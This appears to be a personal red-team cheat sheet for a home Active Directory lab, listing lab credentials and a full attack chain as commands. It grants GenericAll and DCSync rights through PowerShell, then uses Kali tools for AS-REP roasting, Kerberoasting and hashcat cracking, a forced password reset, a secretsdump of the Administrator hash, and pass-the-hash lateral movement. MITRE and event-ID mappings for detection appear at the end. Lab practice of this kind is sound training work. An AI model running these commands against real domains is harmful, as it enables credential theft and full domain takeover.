# Windows AD Lab — Complete Command Reference

#active-directory #redteam #kerberos #acl #dcsync #cheatsheet

## Lab Details
- **Domain:** `lab.local`
- **DC:** `WIN-P1ME9Q5MFDR.lab.local` (`172.20.10.5`)
- **Users:**
  - `pathan` / `Password123` — `DoesNotRequirePreAuth = True`
  - `svc_sql` / `NewPass123!` — SPN `MSSQLSvc/lab.local:1433`
  - `Administrator` / `admin@321` — Domain Admin

---

## 1. Windows Server 22 — PowerShell (Admin)

### Domain / Users / Groups
```powershell
Get-ADDomain
Get-ADDomainController
Get-ADUser -Filter * | Select-Object Name, SamAccountName, Enabled
Get-ADGroupMember "Domain Admins"
```

### Check / Enable AS-REP Target
```powershell
Get-ADUser -Identity pathan -Properties DoesNotRequirePreAuth, ServicePrincipalNames
Set-ADAccountControl -Identity pathan -DoesNotRequirePreAuth $true
```

### Check Kerberoast Target
```powershell
Get-ADUser -Identity svc_sql -Properties DoesNotRequirePreAuth, ServicePrincipalNames
```

### Reset Lab Passwords
```powershell
Set-ADAccountPassword -Identity pathan -Reset -NewPassword (ConvertTo-SecureString "Password123" -AsPlainText -Force)
Set-ADAccountPassword -Identity svc_sql -Reset -NewPassword (ConvertTo-SecureString "Password123" -AsPlainText -Force)
```

### Audit Policy & Event Logs
```powershell
auditpol /get /category:*
Get-WinEvent -FilterHashtable @{LogName='Security'; Id=4768} -MaxEvents 10 | Format-List
Get-WinEvent -FilterHashtable @{LogName='Security'; Id=4769} -MaxEvents 10 | Format-List
```

---

## 2. ACL Abuse — GenericAll
```powershell
$target = Get-ADUser svc_sql
$attacker = Get-ADUser pathan
$acl = Get-Acl "AD:$($target.DistinguishedName)"
$rule = New-Object System.DirectoryServices.ActiveDirectoryAccessRule($attacker.SID, "GenericAll", "Allow")
$acl.AddAccessRule($rule)
Set-Acl -Path "AD:$($target.DistinguishedName)" -AclObject $acl
```
Verify:
```powershell
(Get-Acl "AD:$((Get-ADUser svc_sql).DistinguishedName)").Access |
  Where-Object { $_.IdentityReference -like "*pathan*" }
```
Abuse from Kali:
```bash
bloodyAD -u pathan -p Password123 -d lab.local --host 172.20.10.5 set password svc_sql 'NewPass123!'
netexec smb 172.20.10.5 -u svc_sql -p 'NewPass123!'
```

---

## 3. DCSync Rights & Dump
```powershell
$domain = Get-ADDomain
$sid = (Get-ADUser pathan).SID
$dn = $domain.DistinguishedName
$acl = Get-Acl "AD:$dn"

$guid1 = New-Object System.Guid("1131f6aa-9c07-11d1-f79f-00c04fc2dcd2")
$guid2 = New-Object System.Guid("1131f6ad-9c07-11d1-f79f-00c04fc2dcd2")

$rule1 = New-Object System.DirectoryServices.ActiveDirectoryAccessRule($sid, "ExtendedRight", "Allow", $guid1, "All")
$rule2 = New-Object System.DirectoryServices.ActiveDirectoryAccessRule($sid, "ExtendedRight", "Allow", $guid2, "All")

$acl.AddAccessRule($rule1)
$acl.AddAccessRule($rule2)
Set-Acl -Path "AD:$dn" -AclObject $acl
```
Dump from Kali:
```bash
impacket-secretsdump lab.local/pathan:Password123@172.20.10.5 -just-dc-user Administrator
```

---

## 4. Kali Linux Commands

### AS-REP Roasting
```bash
echo "pathan" > user.txt
impacket-GetNPUsers lab.local/ -dc-ip 172.20.10.5 -usersfile user.txt -format hashcat -outputfile asrep.hash
hashcat -m 18200 asrep.hash /usr/share/wordlists/rockyou.txt
```

### Kerberoasting
```bash
impacket-GetUserSPNs lab.local/pathan:Password123 -dc-ip 172.20.10.5 -request -outputfile kerb.hash
hashcat -m 13100 kerb.hash /usr/share/wordlists/rockyou.txt
```

### Lateral Movement
```bash
netexec smb 172.20.10.5 -u svc_sql -p 'NewPass123!' --shares
netexec smb 172.20.10.5 -u Administrator -H <NTLM_HASH>
```

---

## 5. Key IDs
| Attack | MITRE | Event ID |
|---|---|---|
| AS-REP Roasting | T1558.004 | 4768 |
| Kerberoasting | T1558.003 | 4769 |
| ACL Abuse | T1098 / T1484 | 4662, 4724, 4728/4732 |
| DCSync | T1003.006 | 4662 |
| Lateral Movement | T1021 / T1550.002 | 4624 (3/10), 4648 |

## 6. Hashcat Modes
- `18200` = Kerberos 5 AS-REP etype 23
- `13100` = Kerberos 5 TGS-REP etype 23
